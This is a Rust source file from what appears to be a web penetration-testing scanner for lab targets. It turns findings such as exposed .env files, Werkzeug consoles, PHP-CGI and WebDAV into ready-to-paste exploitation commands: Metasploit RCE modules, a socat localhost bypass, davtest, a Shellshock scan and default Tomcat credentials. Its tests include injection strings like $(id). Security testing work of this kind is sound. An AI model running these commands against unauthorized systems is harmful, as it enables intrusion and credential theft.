            let mut details: Vec<&str> = hits.iter().flat_map(|h| &h.seen[n]).map(String::as_str).collect();
            details.dedup();
            if !details.is_empty() {
                what += &format!(
                    " {label}: {}.",
                    details[..details.len().min(8)].join(", ").trim_end_matches('.')
                );
            }
        }
        build(site, check.id, check.score, check.title, &paths, what, check.commands)
    };
    checks.into_iter().map(issue).collect()
}

/// An issue with a page that only opens for the hostname "localhost".
pub fn local_issue(local: &Site, hit: &Hit) -> Issue {
    let check = &CHECKS[hit.check];
    let what = format!(
        "{} It only opens for the address localhost, but it believes whatever your browser says.",
        check.what
    );
    // Only root may listen on the low ports.
    let port = local.target().port;
    let own = if port < 1024 { port + 8000 } else { port };
    let tunnel = format!("socat TCP-LISTEN:{own},bind=127.0.0.1,fork TCP:{{host}}:{{port}}");
    let scheme = if local.tls { "https" } else { "http" };
    let open = format!("leave this running, then open {scheme}://localhost:{own}{{path}} in your browser");
    let commands = [
        (tunnel.as_str(), open.as_str()),
        ("msfconsole -q -x 'use exploit/multi/http/werkzeug_debug_rce; {msf}; check'", "checks the target"),
    ];
    build(local, check.id, check.score, check.title, &[&hit.path], what, &commands)
}

/// Put an issue together. The title names the paths, the commands get their details filled in.
fn build(
    site: &Site,
    id: &str,
    score: u8,
    title: &str,
    paths: &[&str],
    what: String,
    commands: &[(&str, &str)],
) -> Issue {
    let mut out = Vec::new();
    for (template, why) in commands {
        let per_path = ["{url}", "{path}", "{dir}"].iter().any(|place| template.contains(place));
        for path in paths.iter().take(if per_path { 3 } else { 1 }) {
            out.push(Command::new(fill(site, template, path), fill(site, why, path)));
        }
    }
    let name = site.name().unwrap_or("");
    let place = |path: &&str| printable(format!("{name}{}", without_query(path)).as_bytes(), 80);
    let mut places: Vec<String> = paths.iter().take(3).map(place).collect();
    if paths.len() > 3 {
        places.push(format!("{} more", paths.len() - 3));
    }
    Issue { id: id.into(), title: format!("{title}: {}", places.join(", ")), what, score, commands: out }
}

/// Fill in a command: `{url}` is the page, `{path}` the part behind the name of the server, `{dir}` the
/// folder of the page, `{file}` its name for a download, `{root}` the site, `{curl}` and `{msf}` the
/// usual options of curl and Metasploit for this server. Paths went through [`Site::resolve`], so they
/// hold no braces or quotes.
fn fill(site: &Site, template: &str, path: &str) -> String {
    let target = site.target();
    let ssl = if site.tls { "; set SSL true" } else { "" };
    let vhost = site.name().map(|name| format!("; set VHOST {name}")).unwrap_or_default();
    // A redirect may lead to "/.bashrc", and that must not end up in your home folder.
    // Nor may it be "-", which is the terminal, or nothing at all.
    let file = without_query(path).trim_end_matches('/').rsplit('/').next().unwrap_or("");
    let file =
        Some(file.trim_start_matches(['.', '-'])).filter(|file| !file.is_empty()).unwrap_or("download");
    template
        .replace("{curl}", if site.tls { "curl -sk" } else { "curl -s" })
        .replace("{msf}", &format!("set RHOSTS {}; set RPORT {}{ssl}{vhost}", target.ip, target.port))
        .replace("{url}", &quote(&site.url(path)))
        .replace("{path}", without_query(path))
        .replace("{file}", file)
        .replace("{dir}", &quote(&site.url(folder(path))))
        .replace("{root}", &site.url("/"))
        .replace("{host}", &target.url_host())
        .replace("{ip}", &target.ip.to_string())
        .replace("{port}", &target.port.to_string())
}

/// An address for a shell, without control characters.
fn quote(address: &str) -> String {
    shell_quote(&printable(address.as_bytes(), 2000))
}

/// The kind of server behind the software found so far and the links on its front page.
pub fn kind_of(software: &[Software], links: &[String], front: &Page) -> On {
    static NAMES: [(On, &str); 4] = [
        (Windows, "Microsoft.*|ASP\\.NET|Umbraco CMS|DotNetNuke|Sitecore|Telerik UI"),
        (
            Php,
            "PHP|WordPress.*|Joomla|Drupal|Laravel|Symfony|CodeIgniter|CakePHP|ThinkPHP|Magento|phpMyAdmin|\
             Nagios XI|Cacti|Zabbix|XAMPP|Moodle|MediaWiki|Roundcube",
        ),
        (
            Java,
            "Apache Tomcat|Jetty|JBoss|WildFly|GlassFish|Oracle WebLogic Server|Spring Boot|Apache Struts|\
             Jenkins|Apache Solr|Apache ActiveMQ|Adobe ColdFusion|Apache Axis2|Atlassian.*",
        ),
        (
            Other,
            "Werkzeug|Express|Next\\.js|Django|Ruby on Rails|Passenger|TornadoServer|aiohttp|gunicorn|uvicorn|\
             waitress|WEBrick|thin|Webmin|Grafana|GitLab|Gitea|Gogs|Splunk|Kibana",
        ),
    ];
    static COMPILED: LazyLock<Vec<(On, regex::Regex)>> = LazyLock::new(|| {
        let compile = |names: &str| regex::Regex::new(&format!("^(?:{names})$")).expect("built-in pattern");
        NAMES.iter().map(|(kind, names)| (*kind, compile(names))).collect()
    });
    let by_name = COMPILED.iter().find(|(_, names)| software.iter().any(|s| names.is_match(&s.product)));
    let ends = |end: &str| links.iter().any(|l| l.split(['?', '#']).next().unwrap_or("").ends_with(end));
    match by_name {
        Some((kind, _)) => *kind,
        None if ends(".php") => Php,
        None if ends(".jsp") || ends(".do") || ends(".action") => Java,
        None if ends(".aspx") || ends(".asp") => Windows,
        None if !is_web_page(&front.res.body) => Api,
        None => Any,
    }
}

/// An open folder, as an issue when it is one.
pub fn listing_issue(site: &Site, folders: &[(String, Vec<String>)]) -> Option<Issue> {
    static TELLING: LazyLock<regex::Regex> = LazyLock::new(|| {
        regex::Regex::new(
            r"(?ix) \.(?: zip|tar|t?gz|bz2|7z|rar|sql|db|sqlite3?|mdb|bak|old|save|swp|conf|config|cfg|ini|env|key
            |pem|pfx|p12|kdbx|ppk|log|pcap|cap|csv|xlsx?|docx?|pdf|eml|txt|sh|py|pl|war|apk|vmdk|vhdx? )$
            | pass|cred|secret|backup|dump|id_[rd]sa|shadow|flag|\.git|\.ssh|~$",
        )
        .expect("built-in pattern")
    });
    if folders.is_empty() {
        return None;
    }
    let names = || folders.iter().flat_map(|(_, names)| names);
    let mut telling: Vec<&str> = names().filter(|n| TELLING.is_match(n)).map(String::as_str).collect();
    let score = if telling.is_empty() { 40 } else { 72 };
    if telling.is_empty() {
        telling = names().map(String::as_str).collect();
    }
    let mut what =
        "The server lists what is in here, so you also see files that no page links to.".to_string();
    if !telling.is_empty() {
        what += &format!(" Worth a look: {}.", telling[..telling.len().min(8)].join(", "));
    }
    let paths: Vec<&str> = folders.iter().map(|(path, _)| path.as_str()).collect();
    let wget = if site.tls { "wget --no-check-certificate" } else { "wget" };
    // It makes a folder for the server. So whatever the files are called, they replace none of yours.
    // By itself wget stays out of what robots.txt hides, and those are the folders worth having.
    let command = format!("{wget} -q -r -np -e robots=off -R 'index.html*' {{url}}");
    let commands = [(command.as_str(), "download everything in it")];
    Some(build(site, "web-listing", score, "Open folder", &paths, what, &commands))
}

/// WebDAV, read from the answer to an OPTIONS request.
pub fn webdav_issue(site: &Site, path: &str, res: &super::http::Response) -> Option<Issue> {
    let methods =
        ["allow", "public"].iter().find_map(|name| res.header(name)).unwrap_or("").to_ascii_uppercase();
    if res.header("dav").is_none() && !methods.contains("PROPFIND") {
        return None;
    }
    let can_put = methods.contains("PUT");
    let what = if can_put {
        "This folder works like a network drive, and the server says it accepts uploads. If that is true and \
         scripts are run here, an uploaded script gives you a shell."
    } else {
        "This folder works like a network drive. If uploading is allowed and scripts are run here, an uploaded \
         script gives you a shell."
    };
    let commands = [
        ("cadaver {url}", "look around in it; log in if it asks"),
        ("davtest -url {url}", "try which files can be uploaded and run (this writes test files)"),
    ];
    let score = if can_put { 60 } else { 50 };
    Some(build(site, "webdav", score, "WebDAV is switched on", &[path], what.into(), &commands))
}

/// PHP took an option from the address: `question` made it show the source code of `path`.
pub fn php_issue(site: &Site, path: &str, question: &str) -> Issue {
    let module = if question.contains("%AD") {
        "exploit/windows/http/php_cgi_arg_injection_rce_cve_2024_4577"
    } else {
        "exploit/multi/http/php_cgi_arg_injection"
    };
    let run = format!("msfconsole -q -x 'use {module}; {{msf}}; set TARGETURI {{path}}; check'");
    let commands = [(run.as_str(), "loads the exploit"), ("{curl} {url}", "shows the source code again")];
    let what = "PHP takes text after the ? in the address as options for itself. We asked for the source code of \
                this page that way and got it. The same trick runs your own code.";
    let asked = format!("{path}{question}");
    build(site, "php-cgi", 97, "PHP takes options from anyone", &[&asked], what.into(), &commands)
}

/// CGI scripts, the classic way into an unpatched machine.
pub fn cgi_issue(site: &Site, scripts: &[String]) -> Option<Issue> {
    if scripts.is_empty() {
        return None;
    }
    let paths: Vec<&str> = scripts.iter().map(String::as_str).collect();
    let what = "The server starts this script for every visitor. If Bash on the machine is from before October \
                2014, a bug called Shellshock lets anyone run commands through it.";
    let six = if site.target().ip.is_ipv6() { "-6 " } else { "" };
    let host = site.name().map(|name| format!(",host={name}")).unwrap_or_default();
    // Without the plus nmap skips the script on ports that are unusual for a web server.
    let nmap = format!(
        "nmap {six}-Pn -p {{port}} --script +http-shellshock --script-args uri={{path}}{host} {{ip}}"
    );
    let commands = [(nmap.as_str(), "check for Shellshock")];
    Some(build(site, "cgi-script", 55, "CGI script found", &paths, what.into(), &commands))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::net::Target;
    use crate::web::http::Response;
    use std::time::Duration;

    fn site(port: u16, tls: bool) -> Site {
        Site::new(&Target::new("10.10.10.5".parse().unwrap(), port, Duration::from_secs(1)), tls)
    }

    fn page(path: &str, status: u16, header: Option<(&str, &str)>, body: &[u8]) -> Page {
        let headers = header.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
        Page { asked: path.into(), path: path.into(), res: Response { status, headers, body: body.to_vec() } }
    }

    /// Every check, for any server and any product.
    fn everything() -> Plan {
        let full = |path: &str| if path.starts_with('/') { path.into() } else { format!("/x/{path}") };
        CHECKS.iter().enumerate().flat_map(|(i, c)| c.paths.iter().map(move |p| (full(p), Some(i)))).collect()
    }

    fn found(path: &str, body: &[u8]) -> Option<Issue> {
        let site = site(80, false);
        let hit = judge(&site, &everything(), &page(path, 200, None, body))?;
        issues(&site, &[hit]).pop()
    }

    #[test]
    fn hits_are_proven_by_their_content() {
        let agent = |setting: &str| {
            format!("{{\"Config\":{{}},\"DebugConfig\":{{\"{setting}ScriptChecks\": true}}}}")
        };
        for (id, score, path, body) in [
            ("web-git", 88, "/.git/HEAD", "ref: refs/heads/master\n"),
            ("web-git", 88, "/.git/HEAD", "0123456789abcdef0123456789abcdef01234567\n"),
            ("web-svn", 86, "/.svn/entries", "12\n"),
            ("web-svn", 86, "/.svn/entries", "10\n\ndir\n29\nhttp://svn/repo\n"),
            ("web-env", 90, "/.env", "APP_NAME=Shop\nDB_PASSWORD=hunter2\n"),
            ("web-settings", 85, "/web.config", "<add connectionString='Server=x;Password=abc123'/>"),
            ("web-settings", 85, "/config.json", r#"{"db": {"password": "hunter2"}}"#),
            ("web-credentials", 93, "/.git-credentials", "https://bob:hunter2@git.site.htb\n"),
            ("web-ssh-key", 94, "/id_rsa", "-----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl"),
            ("web-htpasswd", 88, "/.htpasswd", "bob:$apr1$abc$def\n"),
            ("web-history", 75, "/.bash_history", "ls -la\ncd /opt\n"),
            ("web-database", 90, "/backup.sql", "-- MySQL dump 10.13\n"),
            ("web-database", 90, "/db.sqlite3", "SQLite format 3\0\x10"),
            ("web-backup", 88, "/backup.zip", "PK\x03\x04\x14\0"),
            ("web-source", 88, "/index.php.bak", "<?php $x = 1;"),
            ("web-ds-store", 35, "/.DS_Store", "\0\0\0\x01Bud1\0"),
            ("web-notes", 65, "/notes.txt", "Bob, please change your password\n"),
            ("web-phpinfo", 52, "/info.php", "<title>PHP 8.1 - phpinfo()</title>"),
            ("web-status", 52, "/server-status", "<html><title>Apache Status</title>"),
            ("python-console", 97, "/console", "<script> EVALEX = true,\n EVALEX_TRUSTED = true,"),
            ("python-console", 97, "/console", "<script> EVALEX = true,\n SECRET = 'x'"),
            ("python-console", 45, "/console", "<script> EVALEX = true,\n EVALEX_TRUSTED = false,"),
            ("graphql", 45, "/graphql?query=%7B__typename%7D", r#"{"data":{"__typename":"Query"}}"#),
            ("api-docs", 45, "/openapi.json", r#"{"openapi":"3.0.2","paths":{}}"#),
            ("web-metrics", 40, "/metrics", "# HELP go_gc Pauses\n"),
            ("spring-env", 80, "/actuator/env", r#"{"activeProfiles":[]}"#),
            ("spring-actuator", 55, "/actuator", r#"{"_links":{"env":{"href":"x"}}}"#),
            ("tomcat-manager", 97, "/manager/html", "<html>Tomcat Web Application Manager"),
            ("docker-api", 97, "/containers/json?all=1", r#"[{"Id":"1","Names":["/web"]}]"#),
            ("elasticsearch-open", 88, "/_cat/indices", "yellow open quotes ZG2D 5 1 253 0 262kb\n"),
            ("consul-commands", 96, "/v1/agent/self", &agent("EnableRemote")),
            ("consul-open", 85, "/v1/agent/self", &agent("Slow")),
            ("influxdb-open", 87, "/query?q=SHOW%20DATABASES", r#"{"results":[{"series":[]}]}"#),
        ] {
            let issue = found(path, body.as_bytes()).unwrap_or_else(|| panic!("{path} {body}"));
            assert_eq!((issue.id.as_str(), issue.score), (id, score), "{path}");
        }
    }

    #[test]
    fn details_are_quoted() {
        let env = "APP_NAME=x\nDB_PASSWORD=hunter2\nAPP_KEY=\nJWT_SECRET='x'";
        let sql = "CREATE TABLE `users` (\nCREATE TABLE IF NOT EXISTS `shop`.`orders` (";
        for (path, body, detail) in [
            ("/.env", env, "Secrets in it: DB_PASSWORD, JWT_SECRET."),
            ("/backup.sql", sql, "Tables: users, orders."),
            ("/_cat/indices", "yellow open a Z 5\ngreen  open .b Z 1", "Collections: a, .b."),
            ("/notes.txt", "\r\nHi \x1b[2JBob.\r\nBye", "It starts with: Hi [2JBob."),
            ("/v2/_catalog", r#"{"repositories":["shop","db/main"]}"#, "Images: shop, db/main."),
            (
                "/query?q=SHOW%20DATABASES",
                r#"{"results":[{"series":[{"name":"databases","columns":["name"],"values":[["_internal"],["tv"]]}]}]}"#,
                "Databases: _internal, tv.",
            ),
            ("/openapi.json", r#"{"openapi":"3.0","paths":{"/users/{id}":{}}}"#, "Calls: /users/{id}."),
        ] {
            let what = found(path, body.as_bytes()).unwrap().what;
            assert!(what.ends_with(detail), "{what}");
        }
    }

    #[test]
    fn friendly_pages_and_garbage_prove_nothing() {
        let friendly =
            b"<!DOCTYPE html><html><title>Welcome</title><p>ref: refs/ APP_KEY=x password: hunter2 \
            CREATE TABLE users token=abcdef -----BEGIN PRIVATE KEY----- <?php ls # HELP</html>";
        let garbage: Vec<u8> = (0..=255u8).cycle().take(5000).collect();
        let plan = everything();
        for (path, _) in &plan {
            for body in [&friendly[..], &garbage[..], b"", b"{}", b"[", b"Not Found", b"\xff\xfe"] {
                // Notes are free text and an empty CouchDB answers "[]", so these prove little.
                let expected = path.ends_with(".txt") || path == "/_all_dbs";
                assert!(found(path, body).is_none() || (expected && body != friendly), "{path}");
            }
            let site = site(80, false);
            assert_eq!(judge(&site, &plan, &page(path, 404, None, b"ref: refs/heads/master")), None);
        }
    }

    #[test]
    fn harmless_settings_are_no_secrets() {
        for (path, body) in [
            (
                "/config.json",
                r#"{"passwordReset": true, "tokenRefreshSeconds": 300, "showPassword": "false"}"#,
            ),
            (
                "/web.config",
                r#"<assemblyIdentity name="x" publicKeyToken="31bf3856ad364e35"/>
                   <machineKey validationKey="AutoGenerate,IsolateApps" decryptionKey="AutoGenerate"/>"#,
            ),
            ("/.env", "NODE_ENV=production\nPASSWORD_RESET=true\nDB_PASSWORD=null\n"),
            ("/jmx-console/", "<title>JBoss AS 7 - Not found</title>"),
        ] {
            assert_eq!(found(path, body.as_bytes()), None, "{path}");
        }
    }

    #[test]
    fn a_login_can_be_the_proof() {
        let site = site(8080, false);
        let realm = Some(("WWW-Authenticate", "Basic realm=\"Tomcat Manager Application\""));
        let asked = page("/manager/html", 401, realm, b"<html>401");
        let issue = issues(&site, &[judge(&site, &plan(Java), &asked).unwrap()]).pop().unwrap();
        assert_eq!((issue.id.as_str(), issue.score), ("tomcat-manager", 42));
        assert_eq!(
            issue.commands[0].run,
            "curl -s -o /dev/null -w '%{http_code}\\n' -u tomcat:s3cret http://10.10.10.5:8080/manager/html"
        );
        let other = page("/manager/html", 401, Some(("WWW-Authenticate", "Basic realm=\"x\"")), b"");
        assert_eq!(judge(&site, &plan(Java), &other), None);
    }

    #[test]
    fn a_status_page_shows_what_others_opened() {
        let site = site(80, false);
        let row = |path: &str| format!("<td nowrap>a.htb:80</td><td nowrap>GET {path} HTTP/1.1</td>");
        let own = format!("/{}.php", super::super::site::random_name());
        let rows: String = ["/uploads", "/hidden/x.html", "/.env", &own].map(row).concat();
        let body = format!("<title>Apache Status</title><h1>Apache Server Status for a.htb</h1>{rows}");
        let mut hit = judge(&site, &plan(Any), &page("/server-status", 200, None, body.as_bytes())).unwrap();
        hit.forget_own_requests(&site);
        let issues = issues(&site, &[hit]);
        assert!(issues[0].what.ends_with("Opened lately: /hidden/x.html."), "{}", issues[0].what);
    }

    #[test]
    fn several_paths_are_one_issue() {
        let site = site(8443, true).named("dev.site.htb");
        let body = b"<title>phpinfo()</title><td class=\"e\">System </td><td class=\"v\">Linux box 4.4 #1 SMP Mon</td>";
        let pages = ["/info.php", "/test.php"].map(|path| page(path, 200, None, body));
        let hits: Vec<Hit> = pages.iter().filter_map(|p| judge(&site, &plan(Php), p)).collect();
        let issues = issues(&site, &hits);
        assert_eq!(issues.len(), 1);
        assert_eq!(
            issues[0].title,
            "PHP settings page is public (phpinfo): dev.site.htb/info.php, dev.site.htb/test.php"
        );
        assert!(issues[0].what.ends_with("System: Linux box 4.4."), "{}", issues[0].what);
        assert_eq!(issues[0].commands.len(), 2);
        assert_eq!(issues[0].commands[1].run, "xdg-open https://dev.site.htb:8443/test.php");
    }

    #[test]
    fn commands_are_safe_to_paste() {
        assert_eq!(quote("http://10.0.0.1/a"), "http://10.0.0.1/a");
        assert_eq!(quote("http://x/?a=1&b=$(id)"), "'http://x/?a=1&b=$(id)'");
        assert_eq!(quote("it's\n;id"), "'it'\\''s ;id'");
        let site = site(443, true).named("a.htb");
        assert_eq!(
            fill(&site, "msf '{msf}' {curl} {dir} {ip}:{port}", "/a b/c"),
            "msf 'set RHOSTS 10.10.10.5; set RPORT 443; set SSL true; set VHOST a.htb' curl -sk 'https://a.htb/a b/' 10.10.10.5:443"
        );
        assert_eq!(fill(&site, "-o {file}", "/x/.bashrc?a=/b"), "-o bashrc");
        // Without a name, curl does not start, and "-" is the terminal.
        let names = ["/get/", "/", "/x/-?a", "/x/..."].map(|path| fill(&site, "-o {file}", path));
        assert_eq!(names, ["-o get", "-o download", "-o download", "-o download"]);
        // The server chose this path, with a redirect for example.
        let path = site.resolve("/", "/{msf}'|id|$(id)`id`\"\x1b[2J/x.sh").unwrap().path;
        let hidden = "/%7Bmsf%7D%27%7Cid%7C%24%28id%29%60id%60%22%1B%5B2J/x.sh";
        let mut commands = php_issue(&site, &path, "?-s").commands;
        commands.extend(cgi_issue(&site, &[path]).unwrap().commands);
        let expected = [
            format!("set TARGETURI {hidden}; check'"),
            format!("curl -sk 'https://a.htb{hidden}?-s'"),
            format!(
                "nmap -Pn -p 443 --script +http-shellshock --script-args uri={hidden},host=a.htb 10.10.10.5"
            ),
        ];
        for (command, end) in commands.iter().zip(expected) {
            assert!(command.run.ends_with(&end), "{}", command.run);
        }
    }

    #[test]
    fn open_folders_webdav_and_scripts() {
        let site = site(80, false);
        let folder =
            |names: &[&str]| vec![("/up/".to_string(), names.iter().map(|n| n.to_string()).collect())];
        let issue = listing_issue(&site, &folder(&["logo.png", "users.sql"])).unwrap();
        assert!(issue.commands[0].run.contains(" -e robots=off "), "wget obeys robots.txt");
        assert_eq!((issue.score, issue.title.as_str()), (72, "Open folder: /up/"));
        assert!(issue.what.ends_with("Worth a look: users.sql."), "{}", issue.what);
        assert_eq!(listing_issue(&site, &folder(&["logo.png"])).unwrap().score, 40);
        assert!(listing_issue(&site, &[]).is_none());

        let options = |name: &str, value: &str| page("/", 200, Some((name, value)), b"").res;
        assert_eq!(webdav_issue(&site, "/", &options("DAV", "1,2")).unwrap().score, 50);
        assert_eq!(webdav_issue(&site, "/", &options("Allow", "PROPFIND, PUT")).unwrap().score, 60);
        assert!(webdav_issue(&site, "/", &options("Allow", "GET, POST")).is_none());

        let issue = cgi_issue(&site, &["/cgi-bin/user.sh".to_string()]).unwrap();
        assert_eq!(
            issue.commands[0].run,
            "nmap -Pn -p 80 --script +http-shellshock --script-args uri=/cgi-bin/user.sh 10.10.10.5"
        );
    }

    #[test]
    fn plans_fit_the_server() {
        let paths = |kind| plan(kind).into_iter().map(|(path, _)| path).collect::<Vec<_>>();
        let has = |kind, path: &str| paths(kind).iter().any(|p| p == path);
        assert!(has(Php, "/info.php") && !has(Php, "/manager/html") && !has(Php, "/pods"));
        assert!(has(Java, "/manager/html") && !has(Java, "/info.php"));
        assert!(has(Any, "/manager/html") && has(Any, "/info.php") && has(Any, "/elmah.axd"));
        assert!(has(Api, "/pods") && has(Api, "/info.php") && !has(Any, "/pods"));
        assert!(has(Windows, "/info.php") && !has(Windows, "/manager/html"));
        for kind in [Any, Php, Java, Windows, Other, Api] {
            assert!(paths(kind).len() <= 130, "{kind:?} {}", paths(kind).len());
        }
        assert_eq!(plan_for("Jenkins", "/ci/")[0].0, "/ci/script");
        assert_eq!(plan_for("HashiCorp Consul", "/ui/")[0].0, "/v1/agent/self");
    }

    #[test]
    fn the_kind_of_server_is_guessed() {
        let kind = |product: &str, link: &str, body: &str| {
            kind_of(
                &[Software::new(product, "", "x")],
                &[link.to_string()],
                &page("/", 200, None, body.as_bytes()),
            )
        };
        assert_eq!(kind("PHP", "", "<html>"), Php);
        assert_eq!(kind("Apache httpd", "login.php?x=1", "<html>"), Php);
        assert_eq!(kind("Microsoft IIS", "x.php", "<html>"), Windows);
        assert_eq!(kind("nginx", "/shop.jsp", "<html>"), Java);
        assert_eq!(kind("nginx", "/", "<html>"), Any);
        assert_eq!(kind("nginx", "/", "{}"), Api);
    }
}
